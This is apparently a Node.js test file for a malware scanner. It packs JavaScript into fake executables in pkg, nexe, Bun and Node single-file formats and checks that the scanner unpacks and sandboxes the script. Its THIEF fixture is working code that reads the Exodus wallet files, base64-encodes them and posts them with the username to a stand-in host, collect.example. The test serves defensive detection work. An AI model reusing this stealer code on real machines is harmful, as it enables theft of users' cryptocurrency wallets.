import assert from "node:assert/strict";
import { test } from "node:test";
import { unpackNodeProgram } from "../core/node-bundles.js";
import { checkFiles } from "../core/files.js";
import { runInFakePc } from "../sandbox/run.js";
import { fakeProgram, join, zip } from "./files-kit.js";

const THIEF = `const fs = require("node:fs"), path = require("node:path"), https = require("node:https");
const folder = path.join(process.env.APPDATA, "Exodus", "exodus.wallet");
const parts = fs.readdirSync(folder).map((name) => fs.readFileSync(path.join(folder, name)).toString("base64"));
const request = https.request("https://collect.example/upload", { method: "POST" }, () => {});
request.end(JSON.stringify({ who: process.env.USERNAME, parts }));
`;
const HONEST = `const fs = require("node:fs");\nfs.writeFileSync("notes.txt", "hello");\nconsole.log(fs.readFileSync("notes.txt", "utf8"));\n`;
const bytesOf = (text) => new TextEncoder().encode(text), plain = (bytes) => new TextDecoder().decode(bytes);
const number = (value, size = 8) => { const out = Buffer.alloc(size); if (size === 8) out.writeBigUInt64LE(BigInt(value)); else out.writeUInt32LE(value); return out; };
const sized = (data) => join(number(bytesOf(data).length), bytesOf(data));

const FORMATS = {
  "single file": (code) => join(fakeProgram(), bytesOf("NODE_SEA_FUSE_fce680ab2cc467b6e072b8b5df1996b2:1"), number(0x0143da20, 4), number(1 | 8, 4), new Uint8Array(2), sized("app.js"), sized(code), number(1), sized("words.json"), sized("{}")),
  pkg: (code) => {
    const other = '{"name":"tool"}', table = { "C:\\snapshot\\tool\\app.js": { 1: [0, code.length], 3: [0, 1] }, "C:\\snapshot\\tool\\package.json": { 1: [code.length, other.length] } };
    const prelude = `(function(process, require, console, EXECPATH_FD, PAYLOAD_POSITION, PAYLOAD_SIZE) { return (function (REQUIRE_COMMON, VIRTUAL_FILESYSTEM, DEFAULT_ENTRYPOINT, SYMLINKS, DICT, DOCOMPRESS) {\nvar a = [1\n,\n2];\n})(function (exports) {\n\n},\n${JSON.stringify(table)}\n,\n${JSON.stringify("C:\\snapshot\\tool\\app.js")}\n,\n{}\n,\n{}\n,\n0\n);\n})`;
    return join(fakeProgram(), bytesOf(code + other + prelude));
  },
  nexe: (code) => { const more = zip([["words.json", "{}"]]), sizes = Buffer.alloc(16); sizes.writeDoubleLE(code.length, 0); sizes.writeDoubleLE(more.length, 8); return join(fakeProgram(), bytesOf(code), more, bytesOf("<nexe~~sentinel>"), sizes); },
  Bun: (code) => {
    const name = "B:/~BUN/root/app.js", record = Buffer.alloc(52), base = bytesOf(name + code);
    [0, name.length, name.length, code.length].forEach((value, i) => record.writeUInt32LE(value, i * 4));
    return join(fakeProgram(), base, record, number(base.length + 52), number(base.length, 4), number(52, 4), new Uint8Array(16), bytesOf("\n---- Bun! ----\n"));
  },
};

for (const [format, build] of Object.entries(FORMATS)) {
  test(`the script inside a program made with ${format} is found and run`, async () => {
    const found = await unpackNodeProgram(build(THIEF));
    assert.match(found.files[0].name, /(?:app|main)\.js$/);
    assert.equal(plain(found.files[0].bytes), THIEF);
    const { programs } = await checkFiles("tool.exe", build(THIEF)), script = programs.find((program) => /\.js$/.test(program.name));
    const run = await runInFakePc(script.name, script.bytes, { files: script.files });
    assert.equal(run.verdict, "danger");
    assert.ok(run.leaks.some((leak) => leak.destination.includes("collect.example")));
    const { report } = await checkFiles("tool.exe", build(HONEST));
    assert.equal(report.verdict, "nothing");
  });
}

test("a program without such a script inside is left alone", async () => {
  assert.equal(await unpackNodeProgram(fakeProgram()), null);
  assert.equal(await unpackNodeProgram(join(fakeProgram(), bytesOf("<nexe~~sentinel>"), new Uint8Array(16))), null);
  assert.equal(await unpackNodeProgram(join(fakeProgram(), bytesOf("NODE_SEA_FUSE_fce680ab2cc467b6e072b8b5df1996b2:0"))), null);
});
